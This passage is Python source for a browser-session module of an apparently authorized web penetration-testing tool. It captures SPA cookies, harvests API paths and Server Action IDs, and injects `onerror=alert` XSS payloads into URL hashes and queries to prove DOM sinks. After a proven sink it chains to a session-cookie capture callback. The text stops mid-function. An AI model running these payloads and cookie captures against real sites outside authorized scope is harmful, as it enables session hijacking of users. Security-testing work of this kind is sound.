"""Browser / SPA session agent (N23 + N38 + N44 + N46).

CONFIRM-gated Playwright session for SPA login flows, cookie capture into
Cookie A/B/C, and DOM XSS oracle *assist*. N38 deepens Network API graph +
``next-action`` / Server Action ID harvest → N31 matrix seed.

N44 feeds Network JSON bodies / API paths into OpenAPI-less REST property
fuzz (Param Miner analog) and BFLA surface seeds — still ≠ Access.

N46 deepens SPA DOM XSS: default Playwright sink *drive* (hash / search /
postMessage gadgets) beyond ``dom_xss_candidate``, then N36 operator-LHOST
callback on executable sink proof. Opt-out ``BLAZAR_DOM_XSS_DRIVE=0``.

Fail-open when Playwright is not installed.

Rails:
- SCOPE only — refuse out-of-SCOPE navigation
- CONFIRM / CONFIRM ALL for active browser actions
- U1: screenshot / browser open / cookie capture / network graph /
  Server Action IDs / REST fuzz guesses / ``dom_xss_candidate`` alone ≠ Access
  ``dom_xss_proven`` needs dialog/script execution; Access via N36
  ``xss_session_captured`` / existing XSS oracle paths
- Never invent credentials; never weaken ALWAYS_BLOCK
"""

from __future__ import annotations

import os
import re
from dataclasses import dataclass, field
from typing import Any, Callable, Mapping, Sequence
from urllib.parse import parse_qs, urlparse

# Optional Playwright — fail-open when missing.
_PLAYWRIGHT_AVAILABLE = False
try:
    from playwright.sync_api import sync_playwright  # type: ignore

    _PLAYWRIGHT_AVAILABLE = True
except Exception:  # noqa: BLE001 — missing dep / broken install
    sync_playwright = None  # type: ignore[assignment,misc]


_COOKIE_SLOT_ENV = {
    "A": "BLAZAR_HTTP_COOKIE",
    "B": "BLAZAR_HTTP_COOKIE_B",
    "C": "BLAZAR_HTTP_COOKIE_C",
}

_DOM_XSS_SINK_RE = re.compile(
    r"(?i)(?:"
    r"\.innerHTML\s*=|"
    r"document\.write\s*\(|"
    r"eval\s*\(|"
    r"location\.(?:hash|href|search)|"
    r"postMessage\s*\("
    r")"
)

_SCREENSHOT_FALSE_RE = re.compile(
    r"(?i)(?:"
    r"screenshot|"
    r"browser\s+(?:open|session|nav)|"
    r"cookie\s+capture|"
    r"dom_xss_candidate|"
    r"signal≠access|"
    r"playwright\s+(?:unavailable|fail[- ]?open)|"
    r"spa_network_graph|"
    r"server_action(?:_id)?|"
    r"next-action|"
    r"network\s+api\s+graph|"
    r"dom\s+sink\s+hints?\s+only|"
    r"drive\s+opt[- ]?out"
    r")"
)

# N46 — default DOM sink drive marker (distinct from reflected XSS markers).
_DOM_XSS_DRIVE_MARKER = "BlazarDomXss"
_DOM_XSS_DRIVE_CAP = 4

# Next.js / RSC Server Action ID patterns (N38).
_NEXT_ACTION_HEADER_RE = re.compile(
    r"(?i)(?:^|[\r\n;,\s])next-action\s*[:=]\s*([a-zA-Z0-9_-]{8,128})"
)
_NEXT_ACTION_ATTR_RE = re.compile(
    r"""(?i)(?:next-action|data-action(?:-id)?)\s*=\s*["']([a-zA-Z0-9_-]{8,128})["']"""
)
_ACTION_ID_DOLLAR_RE = re.compile(r"\$ACTION_ID_([a-zA-Z0-9_-]{8,128})")
_ACTION_ID_JSON_RE = re.compile(
    r'(?i)"(?:actionId|action_id|nextActionId)"\s*:\s*"([a-zA-Z0-9_-]{8,128})"'
)
_ACTION_HEX_FORM_RE = re.compile(
    r"""(?i)(?:name|value|action)\s*=\s*["']([a-f0-9]{40,128})["']"""
)

# Static asset suffixes to drop from Network API graph (tarpit-safe).
_STATIC_SUFFIX_RE = re.compile(
    r"(?i)\.(?:js|mjs|css|map|png|jpe?g|gif|svg|ico|woff2?|ttf|eot|webp|avif|"
    r"mp4|webm|mp3|pdf|zip)(?:\?|$)"
)
_API_PATH_HINT_RE = re.compile(
    r"(?i)(?:/api/|/graphql|/v\d+/|/_next/data/|/_next/|"
    r"/rpc/|/rest/|/trpc|/__nextjs|/actions?/)"
)


@dataclass
class BrowserCookie:
    """One browser cookie flattened for HTTP Cookie header export."""

    name: str
    value: str
    domain: str = ""
    path: str = "/"


@dataclass
class BrowserSessionResult:
    """Outcome of a CONFIRM-gated browser session action."""

    tag: str
    proven: bool
    access: bool
    note: str
    cookies: list[BrowserCookie] = field(default_factory=list)
    cookie_header: str = ""
    slot: str = "A"  # A / B / C
    navigated: list[str] = field(default_factory=list)
    spa_routes: list[str] = field(default_factory=list)
    network_apis: list[str] = field(default_factory=list)
    server_actions: list[str] = field(default_factory=list)
    network_requests: list[dict[str, Any]] = field(default_factory=list)
    json_keys: list[str] = field(default_factory=list)
    dom_xss_candidate: bool = False
    dom_xss_proven: bool = False
    xss_capture_tag: str = ""
    playwright_used: bool = False
    fail_open: bool = False
    artifacts: dict[str, str] = field(default_factory=dict)


@dataclass
class DomXssDriveResult:
    """Outcome of N46 Playwright DOM sink drive (+ optional N36 callback)."""

    attempted: bool = False
    proven: bool = False
    tag: str = ""  # dom_xss_proven | dom_xss_candidate | ""
    note: str = ""
    poc_url: str = ""
    sink: str = ""
    dialog_fired: bool = False
    marker_reflected: bool = False
    xss_capture_tag: str = ""
    access: bool = False  # True only with xss_session_captured cookies
    artifacts: dict[str, str] = field(default_factory=dict)


def parse_server_action_ids(*blobs: str) -> list[str]:
    """Extract Next.js / RSC Server Action IDs from HTML, headers, or post bodies.

    Returns unique IDs (capped later by matrix seeder). Signal only — ≠ Access.
    """
    out: list[str] = []
    seen: set[str] = set()
    for blob in blobs:
        text = str(blob or "")
        if not text:
            continue
        for rx in (
            _NEXT_ACTION_HEADER_RE,
            _NEXT_ACTION_ATTR_RE,
            _ACTION_ID_DOLLAR_RE,
            _ACTION_ID_JSON_RE,
            _ACTION_HEX_FORM_RE,
        ):
            for m in rx.finditer(text):
                aid = str(m.group(1) or "").strip()
                if not aid or aid.lower() in seen:
                    continue
                # Drop obvious non-IDs (too short hex / HTML junk).
                if len(aid) < 8:
                    continue
                seen.add(aid.lower())
                out.append(aid)
    return out


def _header_blob(headers: Mapping[str, Any] | None) -> str:
    if not headers:
        return ""
    parts: list[str] = []
    for k, v in headers.items():
        parts.append(f"{k}: {v}")
    return "\n".join(parts)


def harvest_network_api_graph(
    requests: Sequence[Mapping[str, Any]] | None,
    *,
    approved_targets: Sequence[str] | None = None,
    origin: str = "",
) -> list[str]:
    """Build in-SCOPE Network API path list from Playwright request records.

    Keeps XHR/fetch/API-looking URLs; drops static assets. OOS hosts refused.
    """
    approved = list(approved_targets or [])
    origin_host = (urlparse(origin).hostname or "").lower().strip(".") if origin else ""
    out: list[str] = []
    seen: set[str] = set()
    for raw in requests or ():
        if not isinstance(raw, Mapping):
            continue
        url = str(raw.get("url") or "").strip()
        if not url.startswith(("http://", "https://")):
            continue
        parsed = urlparse(url)
        host = (parsed.hostname or "").lower().strip(".")
        if not host:
            continue
        # SCOPE gate — prefer approved list; fall back to same-origin host.
        if approved:
            if not host_in_scope(url, approved):
                continue
        elif origin_host and host != origin_host and not host.endswith("." + origin_host):
            continue
        path = parsed.path or "/"
        if _STATIC_SUFFIX_RE.search(path):
            continue
        rtype = str(raw.get("resource_type") or raw.get("type") or "").lower()
        method = str(raw.get("method") or "GET").upper()
        api_like = bool(
            rtype in {"xhr", "fetch"}
            or method in {"POST", "PUT", "PATCH", "DELETE"}
            or _API_PATH_HINT_RE.search(path)
            or parsed.query
        )
        if not api_like and rtype in {"document", "stylesheet", "image", "font", "media"}:
            continue
        if not api_like and rtype and rtype not in {"xhr", "fetch", "other", ""}:
            continue
        # Normalize path (+ keep query param names only as ?a&b hint).
        norm = path if path.startswith("/") else "/" + path
        if parsed.query:
            qnames = list(parse_qs(parsed.query).keys())
            if qnames:
                norm = norm + "?" + "&".join(qnames[:6])
        key = norm.lower()
        if key in seen:
            continue
        seen.add(key)
        out.append(norm)
    return out


def harvest_server_actions_from_requests(
    requests: Sequence[Mapping[str, Any]] | None,
) -> list[str]:
    """Pull ``next-action`` IDs from request headers / post bodies."""
    blobs: list[str] = []
    for raw in requests or ():
        if not isinstance(raw, Mapping):
            continue
        headers = raw.get("headers")
        if isinstance(headers, Mapping):
            # Prefer explicit next-action header key.
            for hk, hv in headers.items():
                if str(hk).lower() == "next-action" and hv:
                    blobs.append(f"next-action: {hv}")
            blobs.append(_header_blob(headers))
        post = raw.get("post_data") or raw.get("postData") or ""
        if post:
            blobs.append(str(post))
    return parse_server_action_ids(*blobs)


def playwright_available() -> bool:
    """True when playwright package imports cleanly."""
    return bool(_PLAYWRIGHT_AVAILABLE)


def host_in_scope(url: str, approved: Sequence[str] | None) -> bool:
    """Return True if URL host is in approved SCOPE (fail closed when empty)."""
    from blazar_core.scope_host import host_in_scope as _host_in_scope

    return _host_in_scope(url, approved)


def cookies_to_header(cookies: Sequence[BrowserCookie | Mapping[str, Any]]) -> str:
    """Flatten cookies into a Cookie request header value."""
    parts: list[str] = []
    for c in cookies:
        if isinstance(c, BrowserCookie):
            name, value = c.name, c.value
        else:
            name = str(c.get("name") or "").strip()
            value = str(c.get("value") or "")
        if name:
            parts.append(f"{name}={value}")
    return "; ".join(parts)


def apply_cookies_to_slot(
    cookie_header: str,
    *,
    slot: str = "A",
    session: Any | None = None,
    environ: Mapping[str, str] | None = None,
) -> dict[str, str]:
    """Write captured cookies into Cookie A/B/C env (+ optional session attrs).

    Returns a small dict of what was set (for HUD / tests). Does **not** stamp
    Access — cookie capture alone is never U1 Access.
    """
    slot_u = (slot or "A").strip().upper()
    if slot_u not in _COOKIE_SLOT_ENV:
        slot_u = "A"
    env_key = _COOKIE_SLOT_ENV[slot_u]
    header = str(cookie_header or "").strip()
    target_env = dict(environ) if environ is not None else os.environ
    if header:
        target_env[env_key] = header
    applied: dict[str, str] = {"slot": slot_u, "env": env_key, "cookie": header}
    if session is not None and header:
        if slot_u == "A":
            session.http_cookie = header
        elif slot_u == "B":
            session.http_cookie_b = header
        elif slot_u == "C":
            session.http_cookie_c = header
    return applied


def detect_dom_xss_sinks(page_source: str) -> list[str]:
    """Heuristic DOM XSS sink hints from HTML/JS (candidate only)."""
    text = page_source or ""
    hits = _DOM_XSS_SINK_RE.findall(text)
    # Normalize to unique strings.
    out: list[str] = []
    seen: set[str] = set()
    for h in hits:
        key = h.strip().lower()
        if key and key not in seen:
            seen.add(key)
            out.append(h.strip())
    return out


def dom_xss_drive_enabled(environ: Mapping[str, str] | None = None) -> bool:
    """True unless operator opts out via ``BLAZAR_DOM_XSS_DRIVE=0``."""
    env = environ if environ is not None else os.environ
    raw = str(env.get("BLAZAR_DOM_XSS_DRIVE", "") or "").strip().lower()
    if raw in {"0", "false", "no", "off", "disable", "disabled"}:
        return False
    return True


def build_dom_xss_drive_urls(
    base_url: str,
    sinks: Sequence[str],
    *,
    marker: str = _DOM_XSS_DRIVE_MARKER,
    cap: int = _DOM_XSS_DRIVE_CAP,
) -> list[dict[str, str]]:
    """Build in-SCOPE SPA PoC navigations for detected DOM sinks (N46).

    Returns dicts with ``kind``, ``url``, ``sink``. Cap keeps tarpit-safe.
    """
    page = str(base_url or "").strip()
    if not page.startswith(("http://", "https://")):
        return []
    page = page.split("#", 1)[0]
    parsed = urlparse(page)
    origin_path = f"{parsed.scheme}://{parsed.netloc}{parsed.path or '/'}"
    sink_blob = " ".join(str(s).lower() for s in sinks)
    plans: list[dict[str, str]] = []

    def _add(kind: str, url: str, sink: str) -> None:
        if len(plans) >= max(1, int(cap or _DOM_XSS_DRIVE_CAP)):
            return
        if any(p.get("url") == url for p in plans):
            return
        plans.append({"kind": kind, "url": url, "sink": sink})

    # Hash → innerHTML / document.write class.
    if any(
        tok in sink_blob
        for tok in ("location.hash", "innerhtml", "document.write", "eval(")
    ):
        frag = f"<img src=x onerror=alert('{marker}')>"
        _add("hash_innerhtml", f"{origin_path}#{frag}", "location.hash→innerHTML")
    # Hash / search reflection gadgets.
    if "location.search" in sink_blob or "location.href" in sink_blob:
        q = f"q=<img src=x onerror=alert('{marker}')>"
        sep = "&" if parsed.query else "?"
        base_q = origin_path
        if parsed.query:
            base_q = f"{origin_path}?{parsed.query}"
        _add("search_innerhtml", f"{base_q}{sep}{q}", "location.search")
    # postMessage sink — still navigate with hash canary for SPA routers.
    if "postmessage" in sink_blob and not plans:
        _add(
            "postmessage_hash",
            f"{origin_path}#pm={marker}",
            "postMessage",
        )
    # Fallback: any sink → hash canary.
    if sinks and not plans:
        _add(
            "hash_canary",
            f"{origin_path}#<img src=x onerror=alert('{marker}')>",
            str(sinks[0]),
        )
    return plans[: max(1, int(cap or _DOM_XSS_DRIVE_CAP))]


def classify_dom_xss_drive(
    *,
    sinks: Sequence[str] | None = None,
    dialog_fired: bool = False,
    marker_reflected: bool = False,
    poc_url: str = "",
    sink: str = "",
    xss_capture_tag: str = "",
    attempted: bool = False,
    drive_disabled: bool = False,
) -> DomXssDriveResult:
    """Classify N46 DOM drive — candidate ≠ Access; proven needs execution."""
    sink_list = [str(s) for s in (sinks or []) if str(s).strip()]
    if drive_disabled:
        return DomXssDriveResult(
            attempted=False,
            proven=False,
            tag="dom_xss_candidate" if sink_list else "",
            note=(
                "dom_xss_candidate sink hints only — DOM drive opt-out "
                "(BLAZAR_DOM_XSS_DRIVE=0; signal≠Access)"
            )
            if sink_list
            else "",
            sink=",".join(sink_list[:3]),
            artifacts={"drive": "0"},
        )
    proven = bool(dialog_fired or marker_reflected)
    capture = str(xss_capture_tag or "").strip().lower()
    access = capture == "xss_session_captured"
    if proven:
        note = (
            f"dom_xss_proven executable sink "
            f"({'dialog' if dialog_fired else 'marker'} on {sink or 'dom'}) "
            f"— script executed"
        )
        if capture == "xss_session_captured":
            note += "; xss_session_captured via N36 operator callback"
        elif capture == "xss_sink_no_cookie":
            note += "; xss_sink_no_cookie (HttpOnly/empty document.cookie)"
        elif capture == "xss_capture_timeout":
            note += "; N36 callback timeout (sink still proven)"
        return DomXssDriveResult(
            attempted=True,
            proven=True,
            tag="dom_xss_proven",
            note=note[:360],
            poc_url=poc_url[:220],
            sink=sink or (sink_list[0] if sink_list else ""),
            dialog_fired=dialog_fired,
            marker_reflected=marker_reflected,
            xss_capture_tag=capture,
            access=access,
            artifacts={
                "dom_sink": sink or "",
                "dom_poc_url": poc_url[:220],
                "xss_capture_tag": capture,
            },
        )
    if attempted or sink_list:
        return DomXssDriveResult(
            attempted=bool(attempted),
            proven=False,
            tag="dom_xss_candidate",
            note=(
                "dom_xss_candidate sink hints "
                f"{', '.join(sink_list[:5]) or sink} "
                "(signal≠Access until XSS oracle / dialog)"
            )[:360],
            poc_url=poc_url[:220],
            sink=sink or (sink_list[0] if sink_list else ""),
            xss_capture_tag=capture,
            access=False,
            artifacts={"dom_poc_url": poc_url[:220]} if poc_url else {},
        )
    return DomXssDriveResult()


def drive_dom_xss_sinks(
    page: Any,
    base_url: str,
    sinks: Sequence[str],
    *,
    approved_targets: Sequence[str] | None = None,
    environ: Mapping[str, str] | None = None,
    marker: str = _DOM_XSS_DRIVE_MARKER,
    run_n36: bool = True,
    simulate_dialog: bool | None = None,
    simulate_cookies: str | None = None,
    skip_playwright_n36: bool = True,
) -> DomXssDriveResult:
    """Actively drive DOM sinks via page navigation (N46).

    Uses Playwright ``page.goto`` + dialog handler when available. Test drivers
    may set ``simulate_dom_xss_dialog=True`` or reflect ``marker`` into
    ``content()`` after ``goto``. Fail-open → candidate. Never silent Access.
    """
    env = environ if environ is not None else os.environ
    sink_list = [str(s) for s in sinks if str(s).strip()]
    if not sink_list:
        return DomXssDriveResult()
    if not dom_xss_drive_enabled(env):
        return classify_dom_xss_drive(sinks=sink_list, drive_disabled=True)

    approved = list(approved_targets or [])
    plans = build_dom_xss_drive_urls(base_url, sink_list, marker=marker)
    if not plans:
        return classify_dom_xss_drive(sinks=sink_list, attempted=False)

    dialog_fired = False
    marker_reflected = False
    poc_url = ""
    sink_used = ""

    def _on_dialog(dialog: Any) -> None:
        nonlocal dialog_fired
        dialog_fired = True
        try:
            dialog.accept()
        except Exception:  # noqa: BLE001
            try:
                dialog.dismiss()
            except Exception:  # noqa: BLE001
                pass

    # Wire dialog handler when Playwright-like.
    if hasattr(page, "on") and callable(getattr(page, "on")):
        try:
            page.on("dialog", _on_dialog)
        except Exception:  # noqa: BLE001
            pass

    # Explicit test stub flag.
    if simulate_dialog is True or bool(getattr(page, "simulate_dom_xss_dialog", False)):
        dialog_fired = True

    for plan in plans:
        url = str(plan.get("url") or "")
        if not url:
            continue
        if approved and not host_in_scope(url.split("#", 1)[0], approved):
            continue
        poc_url = url
        sink_used = str(plan.get("sink") or plan.get("kind") or "")
        try:
            if hasattr(page, "goto") and callable(page.goto):
                page.goto(url, wait_until="domcontentloaded", timeout=15000)
            elif hasattr(page, "navigate") and callable(page.navigate):
                page.navigate(url)
            else:
                # No navigation API — cannot strengthen beyond candidate.
                break
            # Brief settle for hash routers.
            if hasattr(page, "wait_for_timeout"):
                try:
                    page.wait_for_timeout(200)
                except Exception:  # noqa: BLE001
                    pass
            html = ""
            if hasattr(page, "content") and callable(page.content):
                html = str(page.content() or "")
            if marker and marker in html:
                # Prefer executable context (onerror/alert) over bare echo.
                low = html.lower()
                if (
                    "onerror" in low
                    or f"alert('{marker.lower()}'" in low
                    or f'alert("{marker.lower()}"' in low
                    or bool(getattr(page, "simulate_dom_xss_dialog", False))
                ):
                    marker_reflected = True
            if dialog_fired or marker_reflected:
                break
        except Exception:  # noqa: BLE001 — try next PoC
            continue

    result = classify_dom_xss_drive(
        sinks=sink_list,
        dialog_fired=dialog_fired,
        marker_reflected=marker_reflected,
        poc_url=poc_url,
        sink=sink_used,
        attempted=True,
    )

    # N36 callback after executable DOM sink proof.
    if result.proven and run_n36:
        try:
            from blazar_core.xss_callback import run_xss_session_capture

            capture = run_xss_session_capture(
                probe_url=poc_url or base_url,
                marker=marker,
                note=result.note[:120],
                environ=env,
                simulate_cookies=simulate_cookies,
                skip_playwright=skip_playwright_n36 or simulate_cookies is not None,
                wait_secs=float(str(env.get("BLAZAR_XSS_CALLBACK_WAIT", "") or "1.5") or "1.5"),
            )
            result.xss_capture_tag = str(capture.tag or "")
            result.access = capture.tag == "xss_session_captured"
            result.artifacts["xss_capture_tag"] = result.xss_capture_tag
            if capture.callback_url:
                result.artifacts["xss_callback_url"] = capture.callback_url[:220]
            if capture.cookies:
                result.artifacts["captured_cookies"] = capture.cookies[:2000]
            if capture.session_steal_poc:
                result.artifacts["session_steal_poc"] = capture.session_steal_poc[:400]
            # Refresh note with capture outcome.
            result = classify_dom_xss_drive(
                sinks=sink_list,
                dialog_fired=dialog_fired,
                marker_reflected=marker_reflected,
                poc_url=poc_url,
                sink=sink_used,
                xss_capture_tag=result.xss_capture_tag,
                attempted=True,
            )
            result.artifacts.update(
                {
                    k: v
                    for k, v in (capture.artifacts or {}).items()
                    if k in {"callback_url", "session_steal_poc", "captured_cookies", "xss_capture_tag"}
                }
            )
        except Exception as exc:  # noqa: BLE001 — fail-open; keep proven sink
            result.artifacts["n36_fail_open"] = f"{type(exc).__name__}"
    return result


def note_is_browser_signal_only(note: str) -> bool:
    """True when note is screenshot/cookie/browser signal (≠ Access)."""
    return bool(_SCREENSHOT_FALSE_RE.search(note or ""))


def classify_browser_outcome(
    *,
    cookie_header: str = "",
    spa_routes: Sequence[str] | None = None,
    network_apis: Sequence[str] | None = None,
    server_actions: Sequence[str] | None = None,
    dom_sinks: Sequence[str] | None = None,
    screenshot_path: str = "",
    fail_open: bool = False,
    dom_drive: DomXssDriveResult | None = None,
) -> BrowserSessionResult:
    """Classify browser action — never Access from screenshot/cookies alone."""
    sinks = list(dom_sinks or [])
    routes = [r for r in (spa_routes or []) if str(r).strip()]
    apis = [a for a in (network_apis or []) if str(a).strip()]
    actions = [a for a in (server_actions or []) if str(a).strip()]
    header = str(cookie_header or "").strip()
    drive = dom_drive
    if fail_open:
        return BrowserSessionResult(
            tag="browser_fail_open",
            proven=False,
            access=False,
            note=(
                "playwright unavailable — browser_session fail-open "
                "(signal≠Access; install playwright for live SPA)"
            ),
            cookie_header=header,
            spa_routes=routes,
            network_apis=apis,
            server_actions=actions,
            fail_open=True,
            artifacts={"screenshot": screenshot_path} if screenshot_path else {},
        )
    # N46: executable DOM drive wins over candidate-only assist.
    if drive is not None and drive.proven:
        arts = dict(drive.artifacts or {})
        if screenshot_path:
            arts["screenshot"] = screenshot_path
        return BrowserSessionResult(
            tag="dom_xss_proven",
            proven=True,
            access=bool(drive.access),
            note=drive.note or "dom_xss_proven script executed",
            cookie_header=header,
            spa_routes=routes,
            network_apis=apis,
            server_actions=actions,
            dom_xss_candidate=True,
            dom_xss_proven=True,
            xss_capture_tag=drive.xss_capture_tag,
            playwright_used=True,
            artifacts=arts,
        )
    if sinks or (drive is not None and drive.tag == "dom_xss_candidate"):
        note = (
            (drive.note if drive and drive.note else "")
            or (
                "dom_xss_candidate sink hints "
                f"{', '.join(sinks[:5])} (signal≠Access until XSS oracle)"
            )
        )
        arts: dict[str, str] = {}
        if screenshot_path:
            arts["screenshot"] = screenshot_path
        if drive and drive.artifacts:
            arts.update({k: str(v) for k, v in drive.artifacts.items()})
        return BrowserSessionResult(
            tag="dom_xss_candidate",
            proven=False,
            access=False,
            note=note[:360],
            cookie_header=header,
            spa_routes=routes,
            network_apis=apis,
            server_actions=actions,
            dom_xss_candidate=True,
            dom_xss_proven=False,
            xss_capture_tag=(drive.xss_capture_tag if drive else ""),
            playwright_used=True,
            artifacts=arts,
        )
    if header or routes or apis or actions:
        bits: list[str] = []
        if header:
            bits.append("cookie")
        if routes:
            bits.append(f"routes={len(routes)}")
        if apis:
            bits.append(f"network_apis={len(apis)}")
        if actions:
            bits.append(f"server_actions={len(actions)}")
        return BrowserSessionResult(
            tag="browser_session_ok",
            proven=False,
            access=False,
            note=(
                "browser session "
                + "/".join(bits or ["capture"])
                + " (screenshot/cookie/spa_network_graph≠Access; hand off to Cookie A/B/C)"
            ),
            cookie_header=header,
            spa_routes=routes,
            network_apis=apis,
            server_actions=actions,
            playwright_used=True,
            artifacts={"screenshot": screenshot_path} if screenshot_path else {},
        )
    return BrowserSessionResult(
        tag="browser_candidate",
        proven=False,
        access=False,
        note="browser_candidate — no cookies/routes yet (signal≠Access)",
        playwright_used=True,
        artifacts={"screenshot": screenshot_path} if screenshot_path else {},
    )


class _StubPage:
    """Minimal page stand-in for tests / fail-open paths."""

    def __init__(self, url: str = "", content: str = "", cookies: list[dict] | None = None):
        self.url = url
        self._content = content
        self._cookies = list(cookies or [])

    def content(self) -> str:
        return self._content

    def context_cookies(self) -> list[dict]:
        return list(self._cookies)


def run_browser_session(
    start_url: str,
    *,
    approved_targets: Sequence[str] | None = None,
    slot: str = "A",
    actions: Sequence[Mapping[str, Any]] | None = None,
    session: Any | None = None,
    headless: bool = True,
    driver: Any | None = None,
    page_factory: Callable[..., Any] | None = None,
) -> BrowserSessionResult:
    """CONFIRM-gated browser session against an in-SCOPE origin.

    ``driver`` / ``page_factory`` allow unit tests to inject a mock page without
    Playwright. When Playwright is missing and no driver is supplied, returns
    fail-open (never raises; never Access).
    """
    approved = list(approved_targets or [])
    if not approved:
        raw = (
            str(os.environ.get("BLAZAR_APPROVED_TARGETS", "") or "").strip()
            or str(os.environ.get("BLAZAR_SCOPE", "") or "").strip()
        )
        if raw:
            approved = [p.strip() for p in re.split(r"[\s,;]+", raw) if p.strip()]

    url = str(start_url or "").strip()
    if not url.startswith(("http://", "https://")):
        return BrowserSessionResult(
            tag="browser_refused",
            proven=False,
            access=False,
            note="browser_session refused — need http(s) start URL",
        )
    if not host_in_scope(url, approved):
        return BrowserSessionResult(
            tag="browser_refused",
            proven=False,
            access=False,
            note=f"browser_session refused — out of SCOPE: {urlparse(url).hostname}",
        )

    navigated: list[str] = [url]
    spa_routes: list[str] = []
    network_apis: list[str] = []
    server_actions: list[str] = []
    cookie_objs: list[BrowserCookie] = []
    page_html = ""
    screenshot_path = ""
    used_pw = False
    fail_open = False
    captured_requests: list[dict[str, Any]] = []

    # Injected driver (tests) bypasses Playwright.
    if driver is not None or page_factory is not None:
        page = page_factory(url) if page_factory else driver
        page_html = str(getattr(page, "content", lambda: "")() or "")
        raw_cookies = []
        if hasattr(page, "context_cookies"):
            raw_cookies = list(page.context_cookies() or [])
        elif hasattr(page, "cookies"):
            raw_cookies = list(page.cookies() or [])
        for c in raw_cookies:
            if isinstance(c, dict):
                cookie_objs.append(
                    BrowserCookie(
                        name=str(c.get("name") or ""),
                        value=str(c.get("value") or ""),
                        domain=str(c.get("domain") or ""),
                        path=str(c.get("path") or "/"),
                    )
                )
        # Parse hash / path as SPA route hints.
        parsed = urlparse(getattr(page, "url", url) or url)
        if parsed.fragment:
            spa_routes.append("#" + parsed.fragment)
        if parsed.path and parsed.path not in ("/", ""):
            spa_routes.append(parsed.path)
        # N38: allow test drivers to supply network graph / action IDs.
        for item in list(getattr(page, "network_apis", None) or []):
            if str(item).strip():
                network_apis.append(str(item).strip())
        for item in list(getattr(page, "server_actions", None) or []):
            if str(item).strip():
                server_actions.append(str(item).strip())
        for item in list(getattr(page, "network_requests", None) or []):
            if isinstance(item, Mapping):
                captured_requests.append(dict(item))
        used_pw = False
    elif not playwright_available():
        fail_open = True
    else:
        used_pw = True
        try:
            assert sync_playwright is not None
            with sync_playwright() as p:
                browser = p.chromium.launch(headless=headless)
                context = browser.new_context()
                page = context.new_page()

                def _on_request(req: Any) -> None:
                    try:
                        headers = {}
                        try:
                            headers = dict(req.headers or {})
                        except Exception:  # noqa: BLE001
                            headers = {}
                        post = ""
                        try:
                            post = str(req.post_data or "")
                        except Exception:  # noqa: BLE001
                            post = ""
                        captured_requests.append(
                            {
                                "url": str(getattr(req, "url", "") or ""),
                                "method": str(getattr(req, "method", "") or "GET"),
                                "resource_type": str(
                                    getattr(req, "resource_type", "") or ""
                                ),
                                "headers": headers,
                                "post_data": post,
                            }
                        )
                    except Exception:  # noqa: BLE001 — never break nav
                        pass

                page.on("request", _on_request)
                page.goto(url, wait_until="domcontentloaded", timeout=30000)
                # Execute optional click/type actions (CONFIRM-gated by caller).
                for act in actions or []:
                    kind = str(act.get("type") or act.get("action") or "").lower()
                    sel = str(act.get("selector") or act.get("target") or "")
                    val = str(act.get("value") or act.get("text") or "")
                    if kind == "click" and sel:
                        page.click(sel, timeout=10000)
                    elif kind in {"type", "fill"} and sel:
                        page.fill(sel, val, timeout=10000)
                    elif kind == "goto":
                        next_url = val or sel
                        if not host_in_scope(next_url, approved):
                            browser.close()
                            return BrowserSessionResult(
                                tag="browser_refused",
                                proven=False,
                                access=False,
                                note=(
                                    "browser_session refused out-of-SCOPE nav: "
                                    f"{urlparse(next_url).hostname}"
                                ),
                                navigated=navigated,
                                playwright_used=True,
                            )
                        page.goto(next_url, wait_until="domcontentloaded", timeout=30000)
                        navigated.append(next_url)
                # Brief network settle for SPA XHR fanout (tarpit-safe).
                try:
                    page.wait_for_timeout(400)
                except Exception:  # noqa: BLE001
                    pass
                page_html = page.content() or ""
                for c in context.cookies():
                    cookie_objs.append(
                        BrowserCookie(
                            name=str(c.get("name") or ""),
                            value=str(c.get("value") or ""),
                            domain=str(c.get("domain") or ""),
                            path=str(c.get("path") or "/"),
                        )
                    )
                cur = page.url or url
                navigated.append(cur)
                parsed = urlparse(cur)
                if parsed.fragment:
                    spa_routes.append("#" + parsed.fragment)
                if parsed.path and parsed.path not in ("/", ""):
                    spa_routes.append(parsed.path)
                # Optional screenshot for operator assist (≠ Access).
                shot_dir = str(os.environ.get("BLAZAR_BROWSER_SHOT_DIR", "") or "").strip()
                if shot_dir:
                    os.makedirs(shot_dir, exist_ok=True)
                    screenshot_path = os.path.join(shot_dir, "n23_browser.png")
                    page.screenshot(path=screenshot_path, full_page=False)
                browser.close()
        except Exception as exc:  # noqa: BLE001 — fail-open on runtime errors
            fail_open = True
            return BrowserSessionResult(
                tag="browser_fail_open",
                proven=False,
                access=False,
                note=(
                    f"playwright runtime error — fail-open ({type(exc).__name__}: {exc})"
                    " (signal≠Access)"
                ),
                navigated=navigated,
                fail_open=True,
                playwright_used=True,
            )

    # N38: Network API graph + Server Action IDs (HTML + request headers).
    for path in harvest_network_api_graph(
        captured_requests, approved_targets=approved, origin=url
    ):
        if path not in network_apis:
            network_apis.append(path)
    for aid in parse_server_action_ids(page_html):
        if aid not in server_actions:
            server_actions.append(aid)
    for aid in harvest_server_actions_from_requests(captured_requests):
        if aid not in server_actions:
            server_actions.append(aid)

    header = cookies_to_header(cookie_objs)
    sinks = detect_dom_xss_sinks(page_html)
    # N46: default DOM sink drive on SPA routes (opt-out BLAZAR_DOM_XSS_DRIVE=0).
    dom_drive: DomXssDriveResult | None = None
    if sinks and not fail_open:
        drive_page = None
        if driver is not None or page_factory is not None:
            drive_page = page_factory(url) if page_factory and driver is None else (
                driver if driver is not None else None
            )
            # Reuse injected page from earlier branch when still in scope.
            if drive_page is None and "page" in dir():
                pass
        # Prefer live Playwright page when we still hold a reference — for
        # injected drivers, drive against the same object used above.
        if driver is not None:
            drive_page = driver
        elif page_factory is not None:
            drive_page = page_factory(url)
        if drive_page is not None and (
            hasattr(drive_page, "goto")
            or bool(getattr(drive_page, "simulate_dom_xss_dialog", False))
            or hasattr(drive_page, "navigate")
        ):
            try:
                sim_cookies = os.environ.get("BLAZAR_XSS_SIMULATE_COOKIES")
                dom_drive = drive_dom_xss_sinks(
                    drive_page,
                    url,
                    sinks,
                    approved_targets=approved,
                    simulate_cookies=(
                        sim_cookies if sim_cookies not in (None, "") else None
                    ),
                    skip_playwright_n36=True,
                )
            except Exception:  # noqa: BLE001 — fail-open to candidate
                dom_drive = classify_dom_xss_drive(sinks=sinks, attempted=False)
        elif used_pw and not fail_open:
            # Live Playwright path already closed the browser above — candidate
            # only unless operator re-runs with a driver that supports goto.
            # Re-open a short-lived page for drive when Playwright is available.
            try:
                assert sync_playwright is not None
                with sync_playwright() as p:
